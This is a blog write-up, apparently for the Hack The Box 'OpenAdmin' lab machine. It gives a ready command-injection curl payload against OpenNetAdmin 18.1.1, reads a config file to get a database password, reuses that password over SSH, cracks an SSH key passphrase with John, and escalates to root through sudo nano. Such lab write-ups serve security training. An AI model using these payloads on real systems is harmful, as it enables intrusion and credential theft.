---
layout: post
title:  "OpenAdmin"
date:   2026-12-10 12:41:00 -0500
categories: HTB-machine linux easy
tags: HTB CTF writeup opennetadmin rce password-reuse john sudo gtfobins
---

{% raw %}
## Recon

The scan shows only two open ports.

```text
22/tcp open  ssh   OpenSSH 7.6p1
80/tcp open  http  Apache 2.4.29
```

Port 80 has a web app at `/ona`. It is OpenNetAdmin 18.1.1.

## Foothold

This version of OpenNetAdmin has a command injection bug, CVE-2019-25076. The `xajax` handler passes the `ip` value into a shell command without cleaning it. We can put our own command after a `;` and it runs on the box. Replace `CMD` with the command you want to run.

```bash
curl -s -d "xajax=window_submit&xajaxargs[]=tooltips&xajaxargs[]=ip%3D%3E;CMD&xajaxargs[]=ping" http://TARGET/ona/login.php
```

This gives command execution as `www-data`.

## User

### Password reuse to jimmy

As `www-data` I read the OpenNetAdmin database config.

```bash
cat /opt/ona/www/local/config/database_settings.inc.php
```

The config has the database password `n1nj4W4rri0R!`. I tried the same password for SSH as `jimmy`, and it worked. The DB password and the user password are the same.

```bash
ssh jimmy@TARGET
```

### Moving to joanna

On the box there is another Apache site that only listens on localhost, port 52846. I requested its `main.php` page.

```bash
curl http://localhost:52846/main.php
```

The page gives us joanna's RSA private key, and it is encrypted with a passphrase. I saved it as `joanna_key` and cracked the passphrase with `ssh2john` and John.

```bash
ssh2john joanna_key > hash
john hash --wordlist=rockyou.txt
```

The passphrase is `bloodninjas`. Then I logged in as joanna with the key.

```bash
ssh -i joanna_key joanna@TARGET
```

Now we can read the user flag.

```bash
cat user.txt
```

## Root

First I checked what joanna can run with sudo.

```text
(ALL) NOPASSWD: /bin/nano /opt/priv
```

She can run `nano` as root without a password. An editor like this is an easy way to get a shell, and GTFOBins has the steps.

```bash
sudo /bin/nano /opt/priv
```

Inside nano, press `Ctrl+R`, then `Ctrl+X`. This opens a prompt that runs a command. Because nano is running as root, the command runs as root too, and we get a root shell. Then we can read the root flag.

```bash
cat /root/root.txt
```
{% endraw %}
